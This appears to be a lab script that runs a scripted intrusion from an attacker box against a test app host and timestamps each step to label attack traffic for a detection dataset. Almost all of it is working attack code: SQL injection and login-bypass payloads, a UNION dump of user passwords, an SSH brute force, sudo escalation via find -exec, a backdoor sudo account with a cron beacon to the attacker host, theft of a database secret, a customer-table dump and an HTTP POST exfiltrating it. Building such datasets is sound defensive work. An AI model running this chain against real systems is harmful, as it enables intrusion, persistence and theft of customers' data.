#!/usr/bin/env bash
# Runs ON lab-data (the attacker box). The full chain against lab-app:
# web SQL injection -> SSH brute force -> login -> sudo privilege escalation ->
# persistence -> steal DB password -> bulk read customers -> send to attacker.
# Prints "MARK <step> <start|end> <utc>" lines that become labels.csv rows.
set -uo pipefail
: "${APP_IP:?}" "${DATA_IP:?}"
mark() { echo "MARK $1 $2 $(date -u +%Y-%m-%dT%H:%M:%SZ)"; }
J=http://$APP_IP:3000

mark sqli_probe start
for p in "'" "test'--" "'))" ; do
  curl -s -o /dev/null -w "probe %{http_code}\n" --get --data-urlencode "q=$p" "$J/rest/products/search"
done
mark sqli_probe end; sleep 20

mark sqli_login_bypass start
curl -s -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"x"}' "$J/rest/user/login" \
  | python3 -c 'import sys,json; d=json.load(sys.stdin); print("logged in as", d["authentication"]["umail"])' 2>/dev/null || echo "bypass failed"
mark sqli_login_bypass end; sleep 20

mark sqli_union_dump start
curl -s --get --data-urlencode "q=qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--" "$J/rest/products/search" \
  | python3 -c 'import sys,json; print("rows dumped:", len(json.load(sys.stdin)["data"]))' 2>/dev/null || echo "union failed"
mark sqli_union_dump end; sleep 60

mark ssh_bruteforce start
hydra -l deploy -P /root/attacker/passwords.txt -t 4 -f -q -o /root/attacker/hydra.out "ssh://$APP_IP" >/dev/null 2>&1
mark ssh_bruteforce end
pw=$(sed -nE 's/.*password: (.*)$/\1/p' /root/attacker/hydra.out | head -1)
echo "brute force: $( [[ -n "$pw" ]] && echo "password found" || echo "no password found")"
[[ -n "$pw" ]] || { echo "brute force failed"; exit 1; }
sleep 30

SSH="sshpass -p $pw ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR deploy@$APP_IP"
mark ssh_login_recon start
$SSH 'id; uname -a; cat /etc/os-release | head -2; sudo -l 2>/dev/null | tail -1; ls /home'
mark ssh_login_recon end; sleep 30

mark sudo_privesc start
$SSH "sudo find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow | wc -l' \;"
mark sudo_privesc end; sleep 30

mark persistence start
$SSH "sudo find /etc/hostname -exec /bin/bash -c '
  useradd -m -s /bin/bash sysupdate && usermod -aG sudo sysupdate
  echo \"*/10 * * * * root curl -s http://$DATA_IP:8080/beacon >/dev/null\" > /etc/cron.d/sysupdate
  echo persistence planted' \;"
mark persistence end; sleep 30

mark steal_db_secret start
$SSH "sudo find /etc/hostname -exec /bin/bash -c '
  aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption --query Parameter.Value --output text > /root/.p && echo secret stolen' \;"
mark steal_db_secret end; sleep 30

mark bulk_read_customers start
$SSH "sudo find /etc/hostname -exec /bin/bash -c '
  PGPASSWORD=\$(cat /root/.p) PGSSLMODE=require psql -h $DATA_IP -U app_user -d corp -c \"\\copy (SELECT * FROM customers) TO /tmp/.c.csv CSV HEADER\" && wc -l < /tmp/.c.csv' \;"
mark bulk_read_customers end; sleep 20

mark exfil_http start
$SSH "sudo find /etc/hostname -exec /bin/bash -c '
  curl -s -X POST --data-binary @/tmp/.c.csv http://$DATA_IP:8080/upload; echo; rm -f /tmp/.c.csv /root/.p' \;"
mark exfil_http end
